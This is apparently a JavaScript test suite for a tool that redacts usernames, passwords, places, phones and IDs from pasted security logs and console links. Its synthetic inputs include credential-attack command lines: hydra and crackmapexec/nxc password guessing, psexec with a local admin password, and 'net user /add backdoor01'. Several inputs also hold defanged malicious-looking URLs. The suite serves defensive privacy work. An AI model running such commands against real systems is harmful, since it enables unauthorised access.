  { name: 'R10 review: the usual EDR command line with a quoted net.exe, net use, cmdkey, sqlcmd and hydra',
    input: '"C:\\Windows\\system32\\net.exe" user jroe Xq7Rt2Lp9Wz4 /add\nnet use \\\\fs01\\share /user:CONTOSO\\asmith Q9wErT5yUi\ncmdkey /add:srv01 /user:jroe /pass:Autumn2024?\nsqlcmd -S db01 -U sa -P Spring2025?\nhydra -l admin -p Password123 ssh://192.0.2.10',
    gone: ['jroe', 'asmith', 'Xq7Rt2Lp9Wz4', 'Q9wErT5yUi', 'Autumn2024', 'Spring2025', 'Password123'], check: oneWay('Xq7Rt2Lp9Wz4', 'Q9wErT5yUi', 'Autumn2024?', 'Spring2025?', 'Password123') },
  { name: 'R10 review: .\\localadmin, a PSCredential user, a credential tool\'s -u, escaped quotes in -Filter',
    input: 'psexec \\\\srv01 -u .\\localadmin -p Xq7Rt2Lp9Wz4 cmd\n$c = New-Object PSCredential \'jroe\', (ConvertTo-SecureString \'Q9wErT5yUi\' -AsPlainText -Force)\ncrackmapexec smb 192.0.2.10 -u asmith -p Autumn2024?\nGet-ADUser -Filter "SamAccountName -eq \\"yukil\\""',
    gone: ['localadmin', 'jroe', 'asmith', 'yukil'], check: oneWay('Xq7Rt2Lp9Wz4', 'Q9wErT5yUi', 'Autumn2024?') },
  { name: 'R10 review: DOMAIN\\\\user escaped in CEF and JSON: DOMAIN_01\\\\USER_01, the same USER as the account alone', roundTrip: true,
    input: 'CEF:0|V|P|1|1|x|3|suser=WOODG\\\\arjunw act=1\nAccount Name: arjunw\n{"User":"CONTOSO\\\\jroe","EventID":4688}',
    gone: ['WOODG', 'arjunw', 'CONTOSO', 'jroe'], must: [/suser=DOMAIN_\d+\\\\(USER_\d+) act=1\nAccount Name: \1\n\{"User":"DOMAIN_\d+\\\\USER_\d+","EventID":4688\}$/],
    check: out => { try { JSON.parse(out.split('\n')[2]); return ''; } catch (e) { return 'JSON broken'; } } },
  { name: 'R10 review: a one-way secret that is a plain word is replaced where it is, never swept into prose', input: 'Set-LocalUser -Name x1 -NewPassword "Monday"\nMonday morning, the hunter came.\npassword: hunter',
    must: [/^Set-LocalUser -Name x1 -NewPassword "SECRET_\d+"\nMonday morning, the hunter came\.\npassword: SECRET_\d+$/] },
  // ---- Found by the independent review, round 2 (on the fixed build), each failing on that build ----
  { name: 'R10 review 2: a customer host under a public suffix in a host field is still a HOST', input: 'Organization: Contoso Corp\ndhost=contoso-vpn.westeurope.cloudapp.azure.com\nDevice Name: contoso-corp.github.com',
    gone: ['contoso-vpn', 'contoso-corp'], mustNot: [/cloudapp|contoso-corp\.github/] },
  { name: 'R10 review 2: psql, ping and a sub-expression are no one-way secrets', exact: true,
    input: 'psql -h db01 -U postgres -P pager=off -c "SELECT 1"\nping -l 3 -p ffff -c 4 198.51.100.7\nNew-LocalUser -Name x1 -Password "$($cred.Password)"' },
  { name: 'R10 review 2: a compact timestamp followed by digits is no card', exact: true, input: 'ts 20261107004222 1234 rows\nseq 19999999999992 0001 done' },
  { name: 'R10 review 2: a multi-word Windows virtual principal before \\\\ stays, single and escaped', exact: true,
    input: '{"User":"Window Manager\\\\DWM-1"}\n{"User":"IIS APPPOOL\\\\DefaultAppPool"}\nsuser="Font Driver Host\\UMFD-0"\nNT SERVICE\\MSSQLSERVER started' },
  { name: 'R10 review 2: a password that appears earlier on the line is still hidden the second time', input: 'net user jroe Winter2026! /add & net user asmith Winter2026! /add',
    gone: ['jroe', 'asmith', 'Winter2026'], must: [/^net user USER_\d+ SECRET_(\d+) \/add & net user USER_\d+ SECRET_\1 \/add$/] },
  { name: 'R10 review 2: an inner-capital password is hidden everywhere it recurs', input: 'net user jroe MyPass /add\nPassword set to MyPass for jroe.',
    gone: ['MyPass'], must: [/for USER_\d+\.$/] },
  { name: 'R10 review 2: a command after a backtick, a quote in prose, or XML > counts', input: '`net user asmith Spring2026! /add`\nThe process executed "net user bjones Spring2026! /add" on WS01.\n<Data Name="CommandLine">net user croe Spring2026! /add</Data>',
    gone: ['asmith', 'bjones', 'croe', 'Spring2026'], check: oneWay('Spring2026!') },
  { name: 'R10 review 2: a credential tool\'s -p before a long switch is one-way', input: 'nxc smb 192.0.2.10 -u jroe -p Winter --shares\nhydra -l admin -p Summer ssh://192.0.2.11',
    gone: ['jroe', 'Winter', 'Summer'], check: oneWay('Winter', 'Summer') },
  { name: 'R10 review: command lines in a CSV column, a JSON CommandLine field, cmd /c and a KV field',
    input: '2026-11-07T10:01:00Z,ws-fin-07,net user jroe Xq7Rt2Lp9Wz4 /add,cmd.exe\n{"CommandLine":"net user asmith Q9wErT5yUi /add"}\ncmd.exe /c "net user svc-roe Autumn2024? /add"\nprocess_command_line="schtasks /create /s ws01 /u adm-roe /p Spring2025? /tn x"',
    gone: ['jroe', 'asmith', 'svc-roe', 'adm-roe', 'Xq7Rt2Lp9Wz4', 'Q9wErT5yUi', 'Autumn2024', 'Spring2025'], check: oneWay('Xq7Rt2Lp9Wz4', 'Q9wErT5yUi', 'Autumn2024?', 'Spring2025?') },
  { name: 'R10 review: an IBAN whose digits start like a card stays one IBAN token', input: 'IBAN DE45 2002 1234 3456 4567 21 for invoice', must: [/^IBAN IBAN_\d+ for invoice$/] },
  { name: 'R10 review: a card followed by more digits or separated by no-break spaces', input: 'card 4111 1111 1111 1111 12/29\ncard 4111 1111 1111 1111 123 exp\n4111-1111-1111-1111 123\ncard 4111\u00A01111\u00A01111\u00A01111 exp\ncall 0123 4567 8901 2345 67 now',
    must: [/^card CARD_(\d+) 12\/29\ncard CARD_\1 123 exp\nCARD_\d+ 123\ncard CARD_\1 exp\ncall 0123 4567 8901 2345 67 now$/] },
];

// ---- R10b: structured fields and links (1.14.8). Synthetic data only. ----
const R10B_GUEST = 'jane.doe_fabrikam.example#EXT#@contoso.onmicrosoft.com';
const R10B_TID = 'f3c17ee1-ec3e-4e7f-a7ac-3af71ff1aafc';
const R10B_SUB = '22222222-bbbb-4ccc-8ddd-000000000003';
const R10B_CSVJ = '2026-11-07T10:01:00Z,Update user,"[{""id"":""66992449-7461-41c4-a647-cc4244969971"",""displayName"":""Jane Demo"",""type"":""User"",""userPrincipalName"":""jdemo@vanarsdel.example""}]","{""user"":{""userPrincipalName"":""adm@vanarsdel.example""}}"';
// Every CSV cell that holds JSON ("[{""…""}]" or "{""…""}") must parse once its doubled quotes are undone.
const csvJsonValid = out => { const cells = out.match(/"(?:[\[{](?:[^"]|"")*[\]}])"/g) || []; if (!cells.length) return 'no JSON cell'; for (const c of cells) { try { JSON.parse(c.slice(1, -1).replace(/""/g, '"')); } catch (e) { return 'INVALID JSON: ' + c; } } return ''; };
const jsonValid = out => { try { JSON.parse(out); return ''; } catch (e) { return 'INVALID JSON'; } };
const linked = (a, b) => (out, rows) => { const x = rows.find(r => r.key === a.toLowerCase()), y = rows.find(r => r.key === b.toLowerCase()); return x && y && x.token !== y.token && (x.related === y.token || y.related === x.token) ? '' : 'not linked: ' + JSON.stringify([x, y]); };
const R10B = [
  // R10b.1 Guest UPNs (#EXT#): the whole UPN is one USER token, the same in every field, linked to the guest's own address.
  { name: 'R10b.1 a guest UPN in Upn, InitUpn and TargetUpn is one USER token, the same in all three',
    input: 'TimeGenerated\tUpn\tInitUpn\tTargetUpn\tOperationName\n2026-11-07T09:17:00Z\t' + R10B_GUEST + '\t' + R10B_GUEST + '\t' + R10B_GUEST + '\tRedeem external user invite',
    gone: ['jane', 'doe', 'fabrikam', 'contoso', '#EXT#'], must: [/\n2026-11-07T09:17:00Z\t(USER_\d+)\t\1\t\1\tRedeem external user invite$/], roundTrip: true },
  { name: 'R10b.1 a guest UPN after labels, linked to the guest\'s own address (two tokens, so Restore stays exact)',
    input: 'Upn: ' + R10B_GUEST + '\nInitUpn: ' + R10B_GUEST + '\nTargetUpn: ' + R10B_GUEST + '\nEmail: jane.doe@fabrikam.example',
    gone: ['jane', 'doe', 'fabrikam', 'contoso'], must: [/^Upn: (USER_\d+)\nInitUpn: \1\nTargetUpn: \1\nEmail: USER_\d+$/], check: linked(R10B_GUEST, 'jane.doe@fabrikam.example'), roundTrip: true },
  { name: 'R10b.1 the guest\'s own address first, then the guest UPN: still linked',
    input: 'Invited: jane.doe@fabrikam.example\nTargetUpn: ' + R10B_GUEST, gone: ['jane', 'doe', 'fabrikam'], check: linked(R10B_GUEST, 'jane.doe@fabrikam.example') },
  { name: 'R10b.1 a guest UPN in JSON: one token in both keys, the JSON stays valid',
    input: '{"Upn":"ravi.tanaka_northwind.example#EXT#@contoso.onmicrosoft.com","TargetUpn":"ravi.tanaka_northwind.example#EXT#@contoso.onmicrosoft.com","Operation":"Add member to group"}',
    gone: ['ravi', 'tanaka', 'northwind'], must: [/^\{"Upn":"(USER_\d+)","TargetUpn":"\1","Operation":"Add member to group"\}$/], check: jsonValid },
  { name: 'R10b.1 a guest from a public mail service, #ext# in lower case, and the next paste',
    pre: ['TargetUpn: dana.levi1987_gmail.com#EXT#@fabrikamhr.onmicrosoft.com'], input: 'Guest dana.levi1987_gmail.com#ext#@fabrikamhr.onmicrosoft.com redeemed the invite',
    gone: ['dana', 'levi', 'gmail', 'fabrikamhr'], must: [/^Guest USER_01 redeemed the invite$/] },
  { name: 'R10b.1 a local part with an underscore, and the UPN URL-encoded in a link',
    input: 'TargetUpn: jane_doe_fabrikam.example#EXT#@contoso.onmicrosoft.com\nhttps://admin.example/user?upn=jane_doe_fabrikam.example%23EXT%23%40contoso.onmicrosoft.com',
    gone: ['jane', 'doe', 'fabrikam', 'contoso'], keep: ['https://admin.example/user?upn='] },
  { name: 'R10b.1 prose about #EXT# stays', input: 'Guest accounts carry #EXT# in their UPN.', exact: true },

  // R10b.2 User tables and the City column: a label never becomes a token.
  { name: 'R10b.2 a two-column user table: the label Office stays, the office is GEO', input: 'Display Name\tJane Roe\nOffice\tRiverside',
    gone: ['Jane', 'Roe', 'Riverside'], must: [/^Display Name\tNAME_\d+\nOffice\tGEO_\d+$/] },
  { name: 'R10b.2 every row of a user table: Office, Physical Delivery Office Name and City GEO, Company ORG, Manager NAME, Mobile and Telephone PHONE, Department as today',
    input: 'Display Name\tJane Roe\nOffice\tRiverside\nPhysical Delivery Office Name\tLakeview\nCity\tHilltop\nCompany\tNorthwind Traders\nManager\tRavi Tanaka\nMobile\t+1 425 555 0142\nTelephone\t425-555-0199\nDepartment\tFinance',
    must: [/^Display Name\tNAME_\d+\nOffice\tGEO_\d+\nPhysical Delivery Office Name\tGEO_\d+\nCity\tGEO_\d+\nCompany\tORG_\d+\nManager\tNAME_\d+\nMobile\tPHONE_\d+\nTelephone\tPHONE_\d+\nDepartment\tDEPT_\d+$/] },
  { name: 'R10b.2 the same with colons, and the office written again in prose',
    input: 'Display Name: Jane Roe\nOffice: Hilltop\nCity: Riverside\nCompany: Northwind Traders\nManager: Ravi Tanaka\nMobile: +1 425 555 0142\nDepartment: Finance\nJane works from the Hilltop office.',
    must: [/^Display Name: NAME_\d+\nOffice: (GEO_\d+)\nCity: GEO_\d+\nCompany: ORG_\d+\nManager: NAME_\d+\nMobile: PHONE_\d+\nDepartment: DEPT_\d+\nNAME_\d+ works from the \1 office\.$/] },
  { name: 'R10b.2 a two-column table with labels the engine has no category for: the labels stay',
    input: 'Display Name\tJane Roe\nCountry\tCanada\nEmployee Type\tContractor\nState\tOntario', keep: ['\nCountry\t', '\nEmployee Type\t', '\nState\t'], gone: ['Jane', 'Roe'] },
  { name: 'R10b.2 the City column of a sign-in CSV is GEO',
    input: 'TimeGenerated,UserPrincipalName,UserDisplayName,IPAddress,AppDisplayName,City,ResultType\n2026-11-07T02:15:00Z,dieter.nowak@fourthcoffee.example,Dieter Nowak,192.0.2.67,Outlook Mobile,Ashdod,50074\n2026-11-07T02:16:00Z,dieter.nowak@fourthcoffee.example,Dieter Nowak,192.0.2.67,Outlook Mobile,Riverside,0',
    gone: ['Ashdod', 'Riverside', 'Dieter'], keep: ['Outlook Mobile', ',50074\n', 'TimeGenerated,UserPrincipalName,UserDisplayName,IPAddress,AppDisplayName,City,ResultType\n'], must: [/,GEO_\d+,50074\n/, /,GEO_\d+,0$/] },
  { name: 'R10b.2 an Office label inside prose, and values that name no place or phone, stay',
    // R11 (1.14.9): "Office: Building 4" is a place now (R11.6), so it left this list.
    input: 'Microsoft Office: installed on the host.\nBack Office: running\nthe service is running\nOffice: Microsoft 365\nPhone: iPhone 15 Pro', exact: true },
  { name: 'R10b.2 office and city as JSON keys are GEO', input: '{"office":"Riverside","city":"Hilltop","department":"Finance"}', must: [/^\{"office":"GEO_\d+","city":"GEO_\d+","department":"DEPT_\d+"\}$/], check: jsonValid },
  { name: 'R10b.2 values that are not places or phones stay: Office Remote, City N/A, Mobile Yes',
    input: 'Office: Remote\nCity: N/A\nMobile: Yes\nUse remote desktop to connect.', exact: true },

  // R10b.3 CSV-escaped JSON: the display name is NAME, as in plain JSON, and the JSON stays valid.
  { name: 'R10b.3 a display name in CSV-escaped JSON is NAME; the JSON of each cell stays valid', input: R10B_CSVJ,
    gone: ['Jane', 'Demo', 'jdemo', '66992449'], must: [/""displayName"":""NAME_\d+""/], check: csvJsonValid },
  { name: 'R10b.3 the same person in plain text gets the same token', input: R10B_CSVJ + '\nJane Demo confirmed the change.',
    must: [/""displayName"":""(NAME_\d+)""[\s\S]*\n\1 confirmed the change\.$/] },
  { name: 'R10b.3 schema names of modifiedProperties and an app\'s name stay, as in plain JSON',
    input: '2026-11-07T10:02:00Z,Update user,"[{""displayName"":""StrongAuthenticationPhoneAppDetail"",""oldValue"":""[]"",""newValue"":""[]""}]","{""app"":{""displayName"":""Self Service Portal""}}"', exact: true },

  // R10b.4 Bracket-defanged Microsoft console links: the treatment of hXXps console links, with the [.] kept.
  { name: 'R10b.4 a bracket-defanged Defender incident link: the number is ID_REF, the tenant a GUID, the [.] kept',
    input: 'Incident: security[.]microsoft[.]com/incidents/48213?tid=' + R10B_TID,
    gone: ['48213', R10B_TID], must: [/^Incident: security\[\.\]microsoft\[\.\]com\/incidents\/ID_REF_\d+\?tid=GUID_\d+$/], roundTrip: true },
  { name: 'R10b.4 hxxps with bracket dots and an alert id; mixed dots; the same number later',
    input: 'hxxps://security[.]microsoft[.]com/alerts/da637891234567890123_-1234567890?tid=' + R10B_TID + '\nsecurity.microsoft[.]com/incidents/48214\nIncident #48214 was closed',
    must: [/^hxxps:\/\/security\[\.\]microsoft\[\.\]com\/alerts\/GUID_\d+\?tid=GUID_\d+\nsecurity\.microsoft\[\.\]com\/incidents\/(ID_REF_\d+)\nIncident #\1 was closed$/] },
  { name: 'R10b.4 a bracket-defanged Azure portal link: its ids and names, the [.] kept',
    input: 'hxxps://portal[.]azure[.]com/#@' + R10B_TID + '/resource/subscriptions/' + R10B_SUB + '/resourceGroups/rg-soc-weu/providers/Microsoft.OperationalInsights/workspaces/law-contoso-sentinel/overview',
    gone: [R10B_TID, R10B_SUB, 'rg-soc-weu', 'law-contoso'], keep: ['hxxps://portal[.]azure[.]com/#@', '/resource/subscriptions/', '/providers/Microsoft.OperationalInsights/workspaces/'] },
  { name: 'R10b.4 real defanged IOCs stay whole, look-alike hosts included',
    input: 'hxxps://login-verify-portal[.]net/secure/session?id=7Hq2LmX9pR4sT8vW\nevil[.]example[.]com/drop/' + R10B_TID + '\nsecurity-microsoft[.]com/incidents/12345\nsecurity[.]microsoft[.]com[.]evil[.]example/incidents/12345?tid=' + R10B_TID,
    exact: true },

  // R10b.5 XSIAM references: caseId= with five digits is ID_REF; the organization in the XSIAM title is ORG.
  { name: 'R10b.5 caseId= alone on its line (five digits) is ID_REF', input: 'Open investigation #241000\ncaseId=25876\n  caseId=25877',
    gone: ['241000', '25876', '25877'], must: [/^Open investigation #ID_REF_\d+\ncaseId=ID_REF_\d+\n  caseId=ID_REF_\d+$/] },
  { name: 'R10b.5 the XSIAM title\'s organization is ORG when the paste names it elsewhere (the header bar), the same token in prose',
    input: 'LucerneLucerne - Ravi TanakaPending\nCortex XSIAM · Lucerne · Incident #16541\nLucerne asked for an update.',
    gone: ['Lucerne', 'Ravi', 'Tanaka'], must: [/^(ORG_\d+)\1 - NAME_\d+Pending\nCortex XSIAM · \1 · Incident #ID_REF_\d+\n\1 asked for an update\.$/] },
  { name: 'R10b.5 an organization named only in the XSIAM title stays readable: the same place holds threat and tool names (review round 2)',
    input: 'Cortex XSIAM · Lucerne Publishing · Incident #16541', must: [/^Cortex XSIAM · Lucerne Publishing · Incident #ID_REF_\d+$/] },
  { name: 'R10b.5 the title\'s organization and the Customer line share one token', input: 'Customer: Lucerne Publishing\nCortex XSIAM · Lucerne Publishing · Incident #16541',
    must: [/^Customer: (ORG_\d+)\nCortex XSIAM · \1 · Incident #ID_REF_\d+$/] },
  { name: 'R10b.5 an alert category in the XSIAM title stays; a known organization before a category is ORG',
    input: 'Customer: Contoso\nCortex XSIAM · Malware · Incident #241000\nCortex XSIAM · Credential Access · Incident #241001\nCortex XSIAM · Lateral Movement · Alert #241002\nCortex XSIAM · Contoso · Malware · Incident #241003',
    must: [/^Customer: (ORG_\d+)\nCortex XSIAM · Malware · Incident #ID_REF_\d+\nCortex XSIAM · Credential Access · Incident #ID_REF_\d+\nCortex XSIAM · Lateral Movement · Alert #ID_REF_\d+\nCortex XSIAM · \1 · Malware · Incident #ID_REF_\d+$/] },
  { name: 'R10b.5 caseId glued to another word, or with a short number, stays', input: 'mycaseId=25876\ncaseId=42 in the example', exact: true },

  // R10b.6 The header bar with nothing after the status word (the R8 corpus shape).
  { name: 'R10b.6 the header bar ending at the status word', input: 'FabrikamFabrikam - Ravi TanakaPending',
    gone: ['Fabrikam', 'Ravi', 'Tanaka'], must: [/^(ORG_\d+)\1 - NAME_\d+Pending$/] },
  { name: 'R10b.6 the R8 corpus case: a tag and an agent line after it',
    input: 'FabrikamFabrikam - Ravi TanakaPending\nTags: pm_ravi_tanaka soc_t1 fabrikam_integration\nAgent Contoso MDR - SOC - Petra Lindqvist is Idle',
    gone: ['Fabrikam', 'Ravi', 'Tanaka', 'Petra', 'Lindqvist'], must: [/^(ORG_\d+)\1 - (NAME_\d+)Pending\nTags: pm_\2 soc_t1 /] },
  { name: 'R10b.6 a line with no doubled org stays', input: 'Status - Ticket ReviewPending', exact: true },

  // R10b.9 R10 leftovers.
  { name: 'R10b.9 /user: with a space before the account: the password is one-way, never a HOST', input: 'net use \\\\fs01\\c$ /user: jroe Spring2025?',
    gone: ['Spring2025', 'jroe'], mustNot: [/HOST_\d+\?/], check: oneWay('Spring2025?') },
  { name: 'R10b.9 /user:<account> <password> outside net use is one-way; a program after runas /user: stays',
    input: 'The attacker ran /user:jroe Spring2025? on the host\nrunas /user:CONTOSO\\adm-roe cmd.exe\nrunas /user:adm-roe "C:\\Windows\\notepad.exe"',
    gone: ['Spring2025', 'jroe', 'adm-roe'], keep: [' cmd.exe\n', '"C:\\Windows\\notepad.exe"'], mustNot: [/HOST_\d+\?/], check: oneWay('Spring2025?') },
  { name: 'R10b.9 -NewPassword (ConvertTo-SecureString -AsPlainText "x" -Force): the switch before the string',
    input: 'Set-ADAccountPassword -Identity jroe -NewPassword (ConvertTo-SecureString -AsPlainText "Xq7Rt2Lp9Wz4" -Force)\n$s = ConvertTo-SecureString -Force -AsPlainText \'Winter2024!\'',
    gone: ['Xq7Rt2Lp9Wz4', 'Winter2024', 'jroe'], check: oneWay('Xq7Rt2Lp9Wz4', 'Winter2024!') },
  { name: 'R10b.9 a piped "x" | ConvertTo-SecureString',
    input: '$pw = "Xq7Rt2Lp9Wz4" | ConvertTo-SecureString -AsPlainText -Force\n$pw2 = \'Spring2025?\'|ConvertTo-SecureString -AsPlainText -Force\n$pw3 = $plain | ConvertTo-SecureString -AsPlainText -Force',
    gone: ['Xq7Rt2Lp9Wz4', 'Spring2025'], keep: ['$pw3 = $plain | ConvertTo-SecureString'], check: oneWay('Xq7Rt2Lp9Wz4', 'Spring2025?') },
  { name: 'R10b.9 net user "Jane Roe" (quoted, with a space) is USER', input: 'net user "Jane Roe" /domain',
    gone: ['Jane', 'Roe'], must: [/^net user "USER_\d+" \/domain$/], roundTrip: true },
  { name: 'R10b.9 net user /add <name> <password>: the account USER, the password one-way',
    input: 'net user /add backdoor01 Xq7Rt2Lp9Wz4\nnet user /add jroe Spring2025? /domain',
    gone: ['backdoor01', 'jroe', 'Xq7Rt2Lp9Wz4', 'Spring2025'], must: [/^net user \/add USER_\d+ SECRET_\d+\nnet user \/add USER_\d+ SECRET_\d+ \/domain$/], check: oneWay('Xq7Rt2Lp9Wz4', 'Spring2025?') },
  { name: 'R10b.9 a DN as the -Identity value: the account and the domain go, the structure stays',
    input: 'Get-ADUser -Identity "CN=Jane Roe,OU=Users,DC=contoso,DC=local" -Properties *',
    gone: ['Jane', 'Roe', 'contoso'], keep: ['Get-ADUser -Identity "CN=', ',OU=Users,DC=', ',DC=local" -Properties *'], roundTrip: true },
  { name: 'R10b.9 service hosts of Microsoft and Atlassian are public in a host field; a tenant under the same suffix is not',
    input: 'dhost=login.windows.net\nHost Name: graph.windows.net\nhost=api.atlassian.com\ndhost=contosoblob.blob.core.windows.net\ndhost=contoso.atlassian.net',
    keep: ['dhost=login.windows.net\n', 'Host Name: graph.windows.net\n', 'host=api.atlassian.com\n'], gone: ['contosoblob', 'contoso.atlassian'] },

  // ---- Found by the independent review before shipping (round 1), each reproduced by the reviewer on the first candidate ----
  { name: 'R10b review: an office value that is an everyday word stays, and never spreads into prose',
    input: 'Office: Business\nThis looks like business email compromise.\nOffice: Installed\nAgent installed on the host.\nOffice: Legal\nLegal hold applied.\nOffice: see ticket', exact: true },
  { name: 'R10b review: threat, actor and tool names in the XSIAM title stay, beside a category, with an organization word, or with their own domain (rounds 1 and 2)',
    input: 'Cortex XSIAM · Cobalt Strike · Incident #13001\nCobalt Strike beacon seen on the host.\nCortex XSIAM · Kerberoasting · Incident #13002\nCortex XSIAM · AnyDesk · Incident #13003\nConnection to relay-01.net.anydesk.com:443\nCortex XSIAM · Exchange Online · Incident #13004\nCortex XSIAM · Emotet · Malware · Incident #13005\nEmotet observed.\nCortex XSIAM · Lazarus Group · Incident #13006\nLazarus Group TTPs observed.',
    keep: ['· Cobalt Strike ·', 'Cobalt Strike beacon', '· Kerberoasting ·', '· AnyDesk ·', '· Exchange Online ·', '· Emotet · Malware ·', 'Emotet observed.', '· Lazarus Group ·', 'Lazarus Group TTPs observed.'], mustNot: [/ORG_\d+/] },
  { name: 'R10b review: a program after runas /user:, or a version after another tool\'s /user:, is never a password',
    input: 'runas /user:jroe python3\nParent process python3 spawned powershell.exe\nrunas /user:jroe Procmon64\ntool /user:jroe v1.2.3\ntool /user:jroe ABC123',
    keep: [' python3\n', 'process python3 spawned', ' Procmon64\n', ' v1.2.3\n'], mustNot: [/SECRET_\d+/] },
  { name: 'R10b review: a date or a version after a phone label is not a phone; a phone keeps its parentheses',
    input: 'Phone: 2026-11-01\nSign-in at 2026-11-01 10:22\nMobile: 10.0.19045\nBuild 10.0.19045\nTelephone: 11/08/2026\nTelephone: (555) 010-4477',
    must: [/^Phone: 2026-11-01\nSign-in at 2026-11-01 10:22\nMobile: 10\.0\.19045\nBuild 10\.0\.19045\nTelephone: 11\/08\/2026\nTelephone: PHONE_\d+$/] },
  { name: 'R10b review: a console host before a userinfo @, or inside another link, is an IOC and stays whole',
    input: 'IOC: hxxps://security[.]microsoft[.]com:443@evil[.]example/incidents/48213?tid=' + R10B_TID + '\nhxxps://security[.]microsoft[.]com:login@evil[.]example/x\nhxxps://evil[.]example/redirect?u=security[.]microsoft[.]com/incidents/48213\nhxxps://evil[.]example/security[.]microsoft[.]com/incidents/48213\nhxxps://evil[.]example/r?u=security[.]microsoft[.]com%2Fincidents%2F48213',
    exact: true },
  { name: 'R10b review: a city with a note in parentheses: the city is GEO, also in prose; the note stays',
    input: 'City: Springfield (IL)\nThe user flew to Springfield yesterday.\n{"city":"Springfield (IL)"}',
    must: [/^City: (GEO_\d+) \(IL\)\nThe user flew to \1 yesterday\.\n\{"city":"\1 \(IL\)"\}$/] },
  { name: 'R10b review: a host named like a directory label is still a host', input: 'Hostname: pager\n{"DeviceName":"notes"}\nWorkstation Name: fax',
    must: [/^Hostname: HOST_\d+\n\{"DeviceName":"HOST_\d+"\}\nWorkstation Name: HOST_\d+$/] },
  { name: 'R10b review: a CSV-escaped JSON value with an escaped quote stays whole, the JSON valid',
    input: '2026-11-07T10:03:00Z,Update user,"[{""displayName"":""Jane \\""JD\\"" Demo"",""type"":""User""}]"', check: csvJsonValid },
  { name: 'R10b review: a PowerShell variable given to ConvertTo-SecureString is not a password',
    input: 'ConvertTo-SecureString -AsPlainText "$env:ADMIN_PW" -Force\n"$env:PW" | ConvertTo-SecureString -AsPlainText -Force\n$s = ConvertTo-SecureString -AsPlainText "$cred.Password" -Force', exact: true },
  { name: 'R10b review: net use /user: with a space before a DOMAIN\\user, or a quoted account with a space',
    input: 'net use \\\\fs01\\share /user: CONTOSO\\jroe Winter2026!\nnet use \\\\fs01\\share /user: "Jane Roe" Winter2026!',
    gone: ['jroe', 'CONTOSO', 'Jane', 'Roe', 'Winter2026'], check: oneWay('Winter2026!') },
  { name: 'R10b review: DNs with an escaped comma or an apostrophe, one DC label, a child DC label that stays, a built-in container',
    input: 'Get-ADUser -Identity "CN=Roe\\, Jane,OU=Staff,DC=fabrikam,DC=example"\nGet-ADUser -Identity "CN=O\'Brien\\, Sean,OU=Staff,DC=fabrikam,DC=example"\nGet-ADUser -Identity "CN=Ravi Tanaka,OU=Users,DC=northwind"\nGet-ADUser -Identity "CN=Dana Levi,OU=Users,DC=sales,DC=contoso,DC=local"\nThe sales team was notified, for example.\nGet-ADObject -Identity "CN=Domain Controllers,OU=Domain Controllers,DC=contoso,DC=local"\nAll Domain Controllers were patched.',
    gone: ['Roe', 'Jane', 'Brien', 'Sean', 'Ravi', 'Tanaka', 'Dana', 'Levi', 'fabrikam', 'northwind'], keep: ['DC=example"', 'DC=sales,DC=', 'The sales team was notified, for example.', 'CN=Domain Controllers,OU=Domain Controllers,', 'All Domain Controllers were patched.'], roundTrip: true },
  // ---- Found by the independent review, round 2 (on the fixed build), each reproduced by the reviewer on that build ----
  { name: 'R10b review 2: a capitalised everyday office word never spreads into prose; a place keeps its letter case',
    input: 'Office: Backup\nThe backup job failed.\nOffice: North\nThe north wing was closed.\nOffice: Inc\nOffice: Corp\nContoso Inc and Fabrikam Corp were notified.',
    keep: ['Office: Backup\nThe backup job failed.\nOffice: North\nThe north wing was closed.\nOffice: Inc\nOffice: Corp\n'], gone: ['Contoso', 'Fabrikam'] },
  { name: 'R10b review 2: a city with its region after a comma: the city is GEO, also in prose; the region stays',
    input: 'City: Portland, Oregon\nUser was in Portland.\nCity: Washington, D.C.', must: [/^City: (GEO_\d+), Oregon\nUser was in \1\.\nCity: GEO_\d+, D\.C\.$/] },
  { name: 'R10b review 2: a CSV City column with a note in parentheses: the city is GEO, the note stays',
    input: 'Date,Username,City\n2026-11-07,jroe,Springfield (IL)\nThe user flew to Springfield.', must: [/\n2026-11-07,USER_\d+,(GEO_\d+) \(IL\)\nThe user flew to \1\.$/] },
  { name: 'R10b review 2: an encoded console link inside a defanged IOC stays; a plain one inside another link keeps its tokens',
    input: 'hxxps://evil[.]example/redirect?u=hxxps%3A%2F%2Fsecurity[.]microsoft[.]com%2Fincidents%2F48213\nhttps://contoso.example/redirect?u=security.microsoft.com/incidents/48214?tid=' + R10B_TID,
    must: [/^hxxps:\/\/evil\[\.\]example\/redirect\?u=hxxps%3A%2F%2Fsecurity\[\.\]microsoft\[\.\]com%2Fincidents%2F48213\nhttps:\/\/contoso\.example\/redirect\?u=security\.microsoft\.com\/incidents\/ID_REF_\d+\?tid=GUID_\d+$/] },
  { name: 'R10b review 2: key=value, a #comment or a share path after /user: is never a password',
    input: 'tool /user:jroe key=value\ntool /user:jroe #comment\nnet use Z: /user: jroe \\\\fs01\\share Winter2026!', mustNot: [/SECRET_\d+/], keep: ['key=value', '#comment', '\\share'] },
  { name: 'R10b review 2: a password starting with $ in cmd is one-way; a PowerShell variable is not a password',
    input: 'net user jroe $Summer2026! /add\nnet user jroe $pw /add', gone: ['Summer2026', 'jroe'], keep: [' $pw /add'], check: oneWay('$Summer2026!') },
  { name: 'R10b review 2: dotted and unseparated phone numbers after a phone label', input: 'Mobile: 555.010.4479\nTelephone: 0500000000',
    must: [/^Mobile: PHONE_\d+\nTelephone: PHONE_\d+$/] },
  // ---- Found by the independent review, round 3 (on the second fix), each reproduced by the reviewer on that build ----
  { name: 'R10b review 3: a labelled place in another letter case is the same place; prose keeps its own case rule',
    input: 'City\tSpringfield\nCity\tSPRINGFIELD\nThe springfield road was closed.', must: [/^City\t(GEO_\d+)\nCity\t\1\nThe springfield road was closed\.$/] },
  { name: 'R10b review 3: a CSV City column in two letter cases', input: 'Date,Username,City\n2026-11-07,jroe,Riverside\n2026-11-08,jroe,RIVERSIDE\nThe riverside path was closed.',
    must: [/^Date,Username,City\n2026-11-07,(USER_\d+),(GEO_\d+)\n2026-11-08,\1,\2\nThe riverside path was closed\.$/] },
  { name: 'R10b review 3: a region code after the city without a comma stays out of the value', input: 'City: Washington DC\nCity: Springfield IL\nUser in Washington, then Springfield.',
    must: [/^City: (GEO_\d+) DC\nCity: (GEO_\d+) IL\nUser in \1, then \2\.$/] },
  { name: 'R10b review 3: a UNC path given to ConvertTo-SecureString, and a value with no letter after /user:, are no passwords',
    input: 'ConvertTo-SecureString -AsPlainText "\\\\fs01\\share" -Force\ntool /user:jroe 50%', mustNot: [/SECRET_\d+/] },
  { name: 'R10b review 3: epoch seconds and a compact timestamp after a phone label are no phones', input: 'Phone: 1731062400\nPhone: 202611081030', exact: true },
